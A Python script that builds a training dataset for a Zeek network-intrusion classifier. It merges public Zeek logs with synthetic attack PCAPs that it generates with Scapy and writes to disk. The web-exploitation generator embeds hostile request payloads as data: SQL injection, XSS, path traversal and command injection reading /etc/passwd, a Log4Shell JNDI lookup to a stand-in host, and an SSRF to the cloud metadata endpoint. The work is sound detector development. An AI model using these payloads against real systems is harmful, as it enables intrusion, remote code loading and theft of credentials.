#!/usr/bin/env python3
"""
mlops/build_zeek_dataset.py
===========================
Faz 0 ETL Pipeline:
1. Generates diverse minority-class PCAPs (Exfiltration, Web_Exploitation,
   Lateral_Movement) with Scapy and parses them through real `/opt/homebrew/bin/zeek`
   (`LogAscii::use_json=T`) to guarantee authentic Zeek conn.log semantics.
2. Ingests and deduplicates UWF-ZeekData24/Sum25-1 CSVs (`uid`-deduplicated,
   non-`Duplicate` prioritized), IoT-23 `conn.log.labeled`, and local macOS
   `en0` Zeek `conn.log` benign capture.
3. Maps everything into the 8 clean network-observable classes (`ZEEK_8_CLASSES`).
4. Runs causal 60s sliding-window tracking (`SlidingWindowTracker`) per source
   capture stream sorted by `ts` and extracts `ZEEK_24_FEATURES`.
5. Assigns group-isolated `train` / `test` splits (`StratifiedGroupKFold`) over
   5-minute `(source, orig_h, window)` sessions so zero host sessions leak.
"""

from __future__ import annotations

import csv
import glob
import json
import os
import random
import shutil
import subprocess
import sys
import tempfile
from collections import Counter
from pathlib import Path
from typing import Any

import pandas as pd
from scapy.all import IP, TCP, UDP, PcapWriter, Raw  # type: ignore
from sklearn.model_selection import StratifiedGroupKFold

BASE_DIR = Path(__file__).resolve().parent.parent
if str(BASE_DIR) not in sys.path:
    sys.path.insert(0, str(BASE_DIR))

from core.zeek_features import (
    ZEEK_24_FEATURES,
    ZEEK_8_CLASSES,
    SlidingWindowTracker,
    extract_conn_features,
    safe_float,
    safe_int,
)

RAW_DIR = BASE_DIR / "data" / "raw"
UWF_DIR = RAW_DIR / "uwf_zeek"
IOT23_DIR = RAW_DIR / "iot23"
LOCAL_BENIGN_LOG = RAW_DIR / "local_benign" / "conn.log"
GENERATED_PCAP_DIR = RAW_DIR / "generated_zeek_pcaps"

OUTPUT_DATASET_CSV = BASE_DIR / "data" / "zeek_v2_dataset.csv"
OUTPUT_REPORT_JSON = BASE_DIR / "artifacts" / "zeek_dataset_report.json"

ZEEK_BIN = shutil.which("zeek") or "/opt/homebrew/bin/zeek"
RANDOM_SEED = 42

# Clean majority caps (all minority rows and ALL local_benign rows are retained)
CLASS_CAPS: dict[str, int] = {
    "Benign": 35000,
    "Reconnaissance": 25000,
    "Brute_Force": 25000,
    "DoS_DDoS": 20000,
    "C2_Beaconing": 20000,
    "Exfiltration": 5000,
    "Web_Exploitation": 5000,
    "Lateral_Movement": 5000,
}


def _build_tcp_flow_packets(
    src_ip: str,
    dst_ip: str,
    sport: int,
    dport: int,
    start_ts: float,
    req_payload: bytes,
    resp_payload: bytes,
    terminate: str = "SF",
    pkt_dt: float = 0.002,
) -> list[Any]:
    """Build a realistic bi-directional TCP flow with valid SEQ/ACK numbers for Zeek."""
    pkts: list[Any] = []
    t = start_ts
    c_seq = random.randint(10000, 500000)
    s_seq = random.randint(10000, 500000)

    def _add(p: Any, dt: float) -> None:
        nonlocal t
        p.time = t
        pkts.append(p)
        t += dt

    # 3-way handshake
    _add(IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="S", seq=c_seq), pkt_dt)
    _add(IP(src=dst_ip, dst=src_ip) / TCP(sport=dport, dport=sport, flags="SA", seq=s_seq, ack=c_seq + 1), pkt_dt)
    c_seq += 1
    s_seq += 1
    _add(IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), pkt_dt)

    # Client -> Server chunks
    mss = 1440
    for idx in range(0, len(req_payload), mss):
        chunk = req_payload[idx : idx + mss]
        _add(
            IP(src=src_ip, dst=dst_ip)
            / TCP(sport=sport, dport=dport, flags="PA", seq=c_seq, ack=s_seq)
            / Raw(load=chunk),
            pkt_dt,
        )
        c_seq += len(chunk)
        # Periodic server ACK every 3 data segments
        if ((idx // mss) % 3 == 2) or (idx + mss >= len(req_payload)):
            _add(IP(src=dst_ip, dst=src_ip) / TCP(sport=dport, dport=sport, flags="A", seq=s_seq, ack=c_seq), pkt_dt * 0.5)

    # Server -> Client chunks
    if resp_payload:
        for idx in range(0, len(resp_payload), mss):
            chunk = resp_payload[idx : idx + mss]
            _add(
                IP(src=dst_ip, dst=src_ip)
                / TCP(sport=dport, dport=sport, flags="PA", seq=s_seq, ack=c_seq)
                / Raw(load=chunk),
                pkt_dt,
            )
            s_seq += len(chunk)
        _add(IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), pkt_dt * 0.5)

    if terminate == "RSTO":
        _add(IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="RA", seq=c_seq, ack=s_seq), pkt_dt)
    elif terminate == "RSTR":
        _add(IP(src=dst_ip, dst=src_ip) / TCP(sport=dport, dport=sport, flags="RA", seq=s_seq, ack=c_seq), pkt_dt)
    else:
        _add(IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="FA", seq=c_seq, ack=s_seq), pkt_dt)
        c_seq += 1
        _add(IP(src=dst_ip, dst=src_ip) / TCP(sport=dport, dport=sport, flags="FA", seq=s_seq, ack=c_seq), pkt_dt)
        s_seq += 1
        _add(IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="A", seq=c_seq, ack=s_seq), pkt_dt)

    return pkts


def _run_zeek_on_pcap(pcap_path: Path) -> list[dict[str, Any]]:
    """Run real Zeek binary on a PCAP and parse conn.log JSON records."""
    if not Path(ZEEK_BIN).exists():
        raise FileNotFoundError(f"Zeek binary not found at {ZEEK_BIN}")

    with tempfile.TemporaryDirectory(prefix="zeek_parse_") as tmpdir:
        proc = subprocess.run(
            [ZEEK_BIN, "-C", "-r", str(pcap_path), "LogAscii::use_json=T"],
            cwd=tmpdir,
            capture_output=True,
            text=True,
            timeout=120,
        )
        if proc.returncode != 0:
            raise RuntimeError(f"Zeek failed on {pcap_path}: {proc.stderr}")

        conn_log = Path(tmpdir) / "conn.log"
        if not conn_log.exists():
            return []

        records: list[dict[str, Any]] = []
        with conn_log.open("r", encoding="utf-8", errors="ignore") as fp:
            for line in fp:
                line = line.strip()
                if line:
                    records.append(json.loads(line))
        return records


def _generate_minority_zeek_records(rng: random.Random) -> list[dict[str, Any]]:
    """Generate PCAPs for Exfiltration, Web_Exploitation, Lateral_Movement and parse with Zeek."""
    GENERATED_PCAP_DIR.mkdir(parents=True, exist_ok=True)
    all_rows: list[dict[str, Any]] = []

    base_epoch = 1796000000.0
    exfil_ports = [443, 8443, 8080, 22, 21, 9998]
    web_ports = [80, 8080, 8000, 3000, 5000]
    web_paths = [
        b"/login?user=admin'%20OR%201=1--",
        b"/search?q=%3Cscript%3Ealert(1)%3C/script%3E",
        b"/download?file=../../../../etc/passwd",
        b"/api/diagnostics",
        b"/api/version?v=${jndi:ldap://evil.local/a}",
        b"/api/render",
        b"/api/proxy?url=http://169.254.169.254/latest/meta-data/",
    ]
    lateral_ports = [445, 5985, 3389, 135, 139]

    specs = [
        ("exfil.pcap", "Exfiltration"),
        ("web_exploit.pcap", "Web_Exploitation"),
        ("lateral.pcap", "Lateral_Movement"),
        ("dos_flood.pcap", "DoS_DDoS"),
    ]

    for filename, target_label in specs:
        pcap_path = GENERATED_PCAP_DIR / filename
        writer = PcapWriter(str(pcap_path), append=False, sync=False)
        try:
            # 30 isolated host/time sessions x 24 flows = 720 diverse flows per class
            for sess_idx in range(30):
                sess_ts = base_epoch + sess_idx * 420.0
                if target_label == "Exfiltration":
                    src_ip = f"10.10.{sess_idx // 10 + 1}.{(sess_idx % 10) + 10}"
                    dst_ip = f"198.51.100.{sess_idx + 10}"
                    flows_in_sess = rng.randint(18, 26)
                    for f_idx in range(flows_in_sess):
                        sport = 40000 + sess_idx * 30 + f_idx
                        dport = rng.choice(exfil_ports)
                        t0 = sess_ts + f_idx * rng.uniform(4.0, 12.0)
                        up_bytes = rng.randint(45_000, 320_000) if f_idx % 5 != 0 else rng.randint(400_000, 1_100_000)
                        if f_idx % 4 == 0:
                            # UDP asymmetric binary stream
                            n_pkts = max(35, up_bytes // 1024)
                            dt = rng.uniform(0.002, 0.015)
                            for k in range(n_pkts):
                                p = IP(src=src_ip, dst=dst_ip) / UDP(sport=sport, dport=dport) / Raw(load=b"\xaa\x55\x00\xff" * 256)
                                p.time = t0 + k * dt
                                writer.write(p)
                            if rng.random() < 0.5:
                                ack_p = IP(src=dst_ip, dst=src_ip) / UDP(sport=dport, dport=sport) / Raw(load=b"\x01\x00")
                                ack_p.time = t0 + n_pkts * dt + 0.005
                                writer.write(ack_p)
                        else:
                            req = os.urandom(256) * max(1, up_bytes // 256)
                            resp = b"ACK\n" * rng.randint(0, 64)
                            term = rng.choice(["SF", "SF", "RSTO"])
                            pkts = _build_tcp_flow_packets(
                                src_ip, dst_ip, sport, dport, t0, req, resp,
                                terminate=term, pkt_dt=rng.uniform(0.001, 0.008),
                            )
                            for p in pkts:
                                writer.write(p)

                elif target_label == "Web_Exploitation":
                    src_ip = f"203.0.113.{sess_idx + 20}"
                    dst_ip = f"10.20.1.{(sess_idx % 5) + 10}"
                    flows_in_sess = rng.randint(20, 26)
                    for f_idx in range(flows_in_sess):
                        sport = 42000 + sess_idx * 30 + f_idx
                        dport = rng.choice(web_ports)
                        t0 = sess_ts + f_idx * rng.uniform(1.5, 6.0)
                        path = rng.choice(web_paths)
                        if path in (b"/api/diagnostics", b"/api/render"):
                            body = b"host=127.0.0.1; cat /etc/passwd" if path == b"/api/diagnostics" else b"tpl={{7*7}}"
                            body += b"&pad=" + b"A" * rng.randint(20, 400)
                            req = (
                                b"POST " + path + b" HTTP/1.1\r\n"
                                b"Host: victim.local\r\n"
                                b"User-Agent: Mozilla/5.0\r\n"
                                b"Content-Type: application/x-www-form-urlencoded\r\n"
                                + f"Content-Length: {len(body)}\r\n\r\n".encode()
                                + body
                            )
                        else:
                            pad = b"&pad=" + b"X" * rng.randint(10, 350)
                            req = (
                                b"GET " + path + pad + b" HTTP/1.1\r\n"
                                b"Host: victim.local\r\n"
                                b"User-Agent: sqlmap/1.8\r\n\r\n"
                            )
                        status = rng.choice([b"200 OK", b"401 Unauthorized", b"403 Forbidden", b"500 Internal Server Error"])
                        resp_body = b'{"status":"checked","detail":"' + b"R" * rng.randint(80, 2400) + b'"}'
                        resp = (
                            b"HTTP/1.1 " + status + b"\r\n"
                            b"Content-Type: application/json\r\n"
                            + f"Content-Length: {len(resp_body)}\r\n\r\n".encode()
                            + resp_body
                        )
                        pkts = _build_tcp_flow_packets(
                            src_ip, dst_ip, sport, dport, t0, req, resp,
                            terminate=rng.choice(["SF", "SF", "RSTR"]),
                            pkt_dt=rng.uniform(0.002, 0.015),
                        )
                        for p in pkts:
                            writer.write(p)

                elif target_label == "DoS_DDoS":
                    src_ip = f"198.18.{sess_idx // 10 + 1}.{(sess_idx % 10) + 20}"
                    dst_ip = f"10.30.1.{(sess_idx % 4) + 10}"
                    if sess_idx < 8:
                        # UDP Volumetric Flood (mix of multi-flow bursts and high-pkt single UDP flood)
                        dport = rng.choice([9999, 80, 443, 53])
                        n_flows = rng.randint(25, 40)
                        for f_idx in range(n_flows):
                            sport = 46000 + sess_idx * 100 + f_idx
                            t0 = sess_ts + f_idx * 0.05
                            n_pkts = rng.randint(40, 110) if f_idx == 0 else rng.randint(12, 30)
                            for k in range(n_pkts):
                                p = IP(src=src_ip, dst=dst_ip) / UDP(sport=sport, dport=dport) / Raw(load=b"\xde\xad\xbe\xef" * 16)
                                p.time = t0 + k * 0.002
                                writer.write(p)
                    elif sess_idx < 16:
                        # TCP SYN Flood (S0)
                        dport = rng.choice([80, 443, 9998])
                        n_syns = rng.randint(60, 80)
                        for f_idx in range(n_syns):
                            sport = 46000 + sess_idx * 100 + f_idx
                            p = IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="S", seq=1000 + f_idx)
                            p.time = sess_ts + f_idx * 0.04
                            writer.write(p)
                    elif sess_idx < 24:
                        # TCP RST / Raw ACK Flood (RSTO / OTH)
                        dport = rng.choice([80, 9998])
                        n_flows = rng.randint(60, 80)
                        use_raw_ack = (sess_idx % 2 == 1)
                        for f_idx in range(n_flows):
                            sport = 46000 + sess_idx * 100 + f_idx
                            t0 = sess_ts + f_idx * 0.04
                            if use_raw_ack:
                                for k in range(2):
                                    p = IP(src=src_ip, dst=dst_ip) / TCP(sport=sport, dport=dport, flags="A", seq=2000 + k, ack=1)
                                    p.time = t0 + k * 0.001
                                    writer.write(p)
                            else:
                                pkts = _build_tcp_flow_packets(
                                    src_ip, dst_ip, sport, dport, t0, b"", b"",
                                    terminate="RSTO", pkt_dt=0.002,
                                )
                                for p in pkts:
                                    writer.write(p)
                    else:
                        # HTTP Rapid Connection Flood (SF)
                        n_flows = rng.randint(50, 70)
                        req = b"GET / HTTP/1.1\r\nHost: victim.local\r\n\r\n"
                        resp = b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok"
                        for f_idx in range(n_flows):
                            sport = 46000 + sess_idx * 100 + f_idx
                            t0 = sess_ts + f_idx * 0.06
                            pkts = _build_tcp_flow_packets(
                                src_ip, dst_ip, sport, 80, t0, req, resp,
                                terminate="SF", pkt_dt=0.002,
                            )
                            for p in pkts:
                                writer.write(p)

                else:  # Lateral_Movement
                    src_ip = f"172.16.{sess_idx // 10 + 1}.{(sess_idx % 10) + 50}"
                    dst_ip = f"172.16.{sess_idx // 10 + 1}.{(sess_idx % 10) + 80}"
                    flows_in_sess = rng.randint(20, 26)
                    for f_idx in range(flows_in_sess):
                        sport = 44000 + sess_idx * 30 + f_idx
                        dport = rng.choice(lateral_ports)
                        t0 = sess_ts + f_idx * rng.uniform(2.0, 9.0)
                        req_len = rng.randint(1200, 18000)
                        resp_len = rng.randint(350, 9000)
                        # SMB header signature when port 445 so Zeek detects smb/dce_rpc naturally
                        smb_hdr = b"\x00\x00\x00\x40\xfeSMB" if dport == 445 else b"RPC_PIVOT_"
                        req = smb_hdr + b"\x41" * max(64, req_len - len(smb_hdr))
                        resp = smb_hdr + b"\x42" * max(64, resp_len - len(smb_hdr))
                        term = rng.choice(["SF", "RSTR", "RSTO"])
                        pkts = _build_tcp_flow_packets(
                            src_ip, dst_ip, sport, dport, t0, req, resp,
                            terminate=term, pkt_dt=rng.uniform(0.002, 0.025),
                        )
                        for p in pkts:
                            writer.write(p)
        finally:
            writer.close()

        zeek_recs = _run_zeek_on_pcap(pcap_path)
        for rec in zeek_recs:
            rec["_target_label"] = target_label
            rec["_source"] = f"zeek_pcap_{target_label.lower()}"
            all_rows.append(rec)
        print(f"  [PCAP->Zeek] {filename}: parsed {len(zeek_recs)} real Zeek conn rows -> {target_label}")

    return all_rows


def _map_uwf_row(row: dict[str, str]) -> str | None:
    tactic = str(row.get("label_tactic") or "").strip()
    tech = str(row.get("label_technique") or "").strip()
    svc = str(row.get("service") or "").strip().lower()
    dport = safe_int(row.get("dest_port_zeek"), 0)

    if tactic == "none":
        return "Benign"
    if tactic in ("Reconnaissance", "Discovery"):
        return "Reconnaissance"
    if tactic == "Credential Access":
        return "Brute_Force"
    if tactic == "Initial Access":
        if tech == "T1190" or "http" in svc or dport in (80, 443, 8080):
            return "Web_Exploitation"
        return "Lateral_Movement"
    if tactic in ("Lateral Movement", "Defense Evasion", "Privilege Escalation"):
        return "Lateral_Movement"
    if tactic == "Persistence":
        return "C2_Beaconing"
    if tactic == "Exfiltration":
        return "Exfiltration"
    return None


def _load_uwf_records() -> list[dict[str, Any]]:
    csv_files = sorted(glob.glob(str(UWF_DIR / "*.csv")))
    if not csv_files:
        raise FileNotFoundError(f"No UWF CSV files found under {UWF_DIR}")

    raw_rows: list[dict[str, str]] = []
    for path in csv_files:
        with open(path, "r", encoding="utf-8", errors="ignore") as fp:
            for row in csv.DictReader(fp):
                raw_rows.append(row)

    # Sort non-Duplicate techniques first so multi-tactic uids keep their primary label
    raw_rows.sort(key=lambda r: (r.get("label_technique") == "Duplicate"))

    seen_uids: set[str] = set()
    records: list[dict[str, Any]] = []
    for row in raw_rows:
        uid = str(row.get("uid") or "")
        if uid and uid in seen_uids:
            continue
        mapped = _map_uwf_row(row)
        if mapped is None:
            continue
        if uid:
            seen_uids.add(uid)
        rec = dict(row)
        rec["_target_label"] = mapped
        rec["_source"] = "uwf_zeek"
        records.append(rec)

    print(f"  [UWF CSV] deduplicated={len(records)} rows from {len(csv_files)} files")
    return records


def _map_iot23_row(label: str, det_label: str) -> str | None:
    if label == "Benign":
        return "Benign"
    det = det_label.strip()
    if det == "PartOfAHorizontalPortScan":
        return "Reconnaissance"
    if det == "DDoS":
        return "DoS_DDoS"
    if det.startswith("C&C"):
        return "C2_Beaconing"
    if det == "Attack":
        return "Brute_Force"
    return None


def _load_iot23_records() -> list[dict[str, Any]]:
    labeled_files = sorted(glob.glob(str(IOT23_DIR / "*.labeled")))
    if not labeled_files:
        raise FileNotFoundError(f"No IoT-23 .labeled files found under {IOT23_DIR}")

    records: list[dict[str, Any]] = []
    for path in labeled_files:
        src_name = f"iot23_{Path(path).stem}"
        fields: list[str] = []
        with open(path, "r", encoding="utf-8", errors="ignore") as fp:
            for line in fp:
                if line.startswith("#fields"):
                    fields = line.strip().split()[1:]
                    continue
                if line.startswith("#") or not line.strip():
                    continue
                parts = line.rstrip("\r\n").split()
                if len(parts) < 23 or not fields:
                    continue
                # First 21 fields match fields[:-2], last two are label & detailed-label
                rec: dict[str, Any] = dict(zip(fields[:20], parts[:20]))
                label = parts[-2]
                det_label = parts[-1]
                mapped = _map_iot23_row(label, det_label)
                if mapped is None:
                    continue
                rec["_target_label"] = mapped
                rec["_source"] = src_name
                records.append(rec)

    print(f"  [IoT-23] loaded={len(records)} rows from {len(labeled_files)} files")
    return records


def _load_local_benign_records() -> list[dict[str, Any]]:
    if not LOCAL_BENIGN_LOG.exists():
        print(f"  [Local Benign] WARNING: {LOCAL_BENIGN_LOG} not found")
        return []
    records: list[dict[str, Any]] = []
    with LOCAL_BENIGN_LOG.open("r", encoding="utf-8", errors="ignore") as fp:
        for line in fp:
            line = line.strip()
            if not line:
                continue
            rec = json.loads(line)
            rec["_target_label"] = "Benign"
            rec["_source"] = "local_benign"
            records.append(rec)
    print(f"  [Local Benign] loaded={len(records)} real en0 Zeek conn rows")
    return records


def _get_field_ts(rec: dict[str, Any]) -> float:
    return safe_float(rec.get("ts") or rec.get("timestamp"), 0.0, non_negative=False)


def _get_orig_h(rec: dict[str, Any]) -> str:
    return str(rec.get("id.orig_h") or rec.get("src_ip_zeek") or rec.get("src_ip") or "unknown")


def build_dataset() -> pd.DataFrame:
    rng = random.Random(RANDOM_SEED)
    print("Loading & harmonizing Zeek-native sources...")

    raw_records: list[dict[str, Any]] = []
    raw_records.extend(_load_uwf_records())
    raw_records.extend(_load_iot23_records())
    raw_records.extend(_load_local_benign_records())
    raw_records.extend(_generate_minority_zeek_records(rng))

    # Group by _source and sort chronologically for causal 60s SlidingWindowTracker
    by_source: dict[str, list[dict[str, Any]]] = {}
    for rec in raw_records:
        by_source.setdefault(rec["_source"], []).append(rec)

    processed_rows: list[dict[str, Any]] = []
    for src_name, src_recs in by_source.items():
        src_recs.sort(key=_get_field_ts)
        tracker = SlidingWindowTracker(window_seconds=60.0)
        bucket_counts: Counter[tuple[str, str, int]] = Counter()
        for rec in src_recs:
            win_stats = tracker.update(rec)
            feats = extract_conn_features(rec, window_stats=win_stats)
            ts = _get_field_ts(rec)
            orig_h = _get_orig_h(rec)
            bucket_key = (src_name, orig_h, int(ts // 300))
            block_id = bucket_counts[bucket_key] // 500
            bucket_counts[bucket_key] += 1
            row_out: dict[str, Any] = dict(feats)
            row_out["label"] = rec["_target_label"]
            row_out["source"] = src_name
            row_out["session_group"] = f"{src_name}::{orig_h}::{int(ts // 300)}::b{block_id}"
            processed_rows.append(row_out)

    df_all = pd.DataFrame(processed_rows)
    print("\nRaw harmonized class counts before capping:")
    print(df_all["label"].value_counts().to_string())

    # Balanced capping per class while keeping ALL local_benign rows and multi-source diversity
    sampled_parts: list[pd.DataFrame] = []
    for cls_name in ZEEK_8_CLASSES:
        cls_df = df_all[df_all["label"] == cls_name]
        if cls_name == "DoS_DDoS":
            pcap_dos = cls_df[cls_df["source"].astype(str).str.startswith("zeek_pcap_")]
            iot_dos = cls_df[~cls_df["source"].astype(str).str.startswith("zeek_pcap_")]
            iot_oth = iot_dos[iot_dos["conn_state_id"] == 13.0]
            iot_non_oth = iot_dos[iot_dos["conn_state_id"] != 13.0]
            if len(iot_oth) > 3000:
                iot_oth = iot_oth.sample(n=3000, random_state=RANDOM_SEED)
            sampled_parts.append(pd.concat([pcap_dos, iot_non_oth, iot_oth], ignore_index=True))
            continue
        cap = CLASS_CAPS.get(cls_name, len(cls_df))
        if len(cls_df) <= cap:
            sampled_parts.append(cls_df)
            continue

        if cls_name == "Benign":
            # Always keep 100% of local_benign rows, fill rest stratified across uwf & iot23
            local_df = cls_df[cls_df["source"] == "local_benign"]
            other_df = cls_df[cls_df["source"] != "local_benign"]
            rem = max(0, cap - len(local_df))
            # Balanced sample from uwf vs iot23 benign
            uwf_b = other_df[other_df["source"] == "uwf_zeek"]
            iot_b = other_df[other_df["source"] != "uwf_zeek"]
            n_iot = min(len(iot_b), rem // 4)
            n_uwf = min(len(uwf_b), rem - n_iot)
            parts = [local_df]
            if n_uwf > 0:
                parts.append(uwf_b.sample(n=n_uwf, random_state=RANDOM_SEED))
            if n_iot > 0:
                parts.append(iot_b.sample(n=n_iot, random_state=RANDOM_SEED))
            sampled_parts.append(pd.concat(parts, ignore_index=True))
        elif cls_name == "Reconnaissance":
            # Keep balanced mix between UWF Reconnaissance/Discovery and IoT-23 PortScan
            uwf_r = cls_df[cls_df["source"] == "uwf_zeek"]
            iot_r = cls_df[cls_df["source"] != "uwf_zeek"]
            n_uwf = min(len(uwf_r), cap // 2)
            n_iot = min(len(iot_r), cap - n_uwf)
            sampled_parts.append(
                pd.concat(
                    [
                        uwf_r.sample(n=n_uwf, random_state=RANDOM_SEED),
                        iot_r.sample(n=n_iot, random_state=RANDOM_SEED),
                    ],
                    ignore_index=True,
                )
            )
        elif cls_name == "Brute_Force":
            uwf_bf = cls_df[cls_df["source"] == "uwf_zeek"]
            iot_bf = cls_df[cls_df["source"] != "uwf_zeek"]
            n_iot = min(len(iot_bf), len(iot_bf))  # keep all 5962 IoT-23 SSH attacks
            n_uwf = min(len(uwf_bf), cap - n_iot)
            sampled_parts.append(
                pd.concat(
                    [
                        uwf_bf.sample(n=n_uwf, random_state=RANDOM_SEED),
                        iot_bf,
                    ],
                    ignore_index=True,
                )
            )
        else:
            sampled_parts.append(cls_df.sample(n=cap, random_state=RANDOM_SEED))

    df = pd.concat(sampled_parts, ignore_index=True)

    # Group-isolated 80/20 train/test split using StratifiedGroupKFold (5 folds -> fold 0 is test)
    sgkf = StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=RANDOM_SEED)
    train_idx, test_idx = next(sgkf.split(df[ZEEK_24_FEATURES], df["label"], df["session_group"]))
    df["split"] = "train"
    df.loc[test_idx, "split"] = "test"

    # Reorder columns cleanly
    ordered_cols = ZEEK_24_FEATURES + ["label", "source", "session_group", "split"]
    df = df[ordered_cols]

    OUTPUT_DATASET_CSV.parent.mkdir(parents=True, exist_ok=True)
    OUTPUT_REPORT_JSON.parent.mkdir(parents=True, exist_ok=True)
    df.to_csv(OUTPUT_DATASET_CSV, index=False)

    train_groups = set(df.loc[df["split"] == "train", "session_group"])
    test_groups = set(df.loc[df["split"] == "test", "session_group"])
    group_overlap = len(train_groups & test_groups)

    report = {
        "output_csv": str(OUTPUT_DATASET_CSV.relative_to(BASE_DIR)),
        "total_rows": int(len(df)),
        "num_features": len(ZEEK_24_FEATURES),
        "features": ZEEK_24_FEATURES,
        "classes": ZEEK_8_CLASSES,
        "class_distribution": {k: int(v) for k, v in df["label"].value_counts().to_dict().items()},
        "source_distribution": {k: int(v) for k, v in df["source"].value_counts().to_dict().items()},
        "split_counts": {k: int(v) for k, v in df["split"].value_counts().to_dict().items()},
        "session_group_overlap_between_train_and_test": group_overlap,
        "local_benign_rows": int((df["source"] == "local_benign").sum()),
    }
    OUTPUT_REPORT_JSON.write_text(json.dumps(report, indent=2), encoding="utf-8")

    print("\nSaved unified dataset:", OUTPUT_DATASET_CSV)
    print("Capped class distribution:")
    print(df["label"].value_counts().to_string())
    print(f"Split counts: {report['split_counts']} | session_group overlap={group_overlap}")
    return df


if __name__ == "__main__":
    build_dataset()
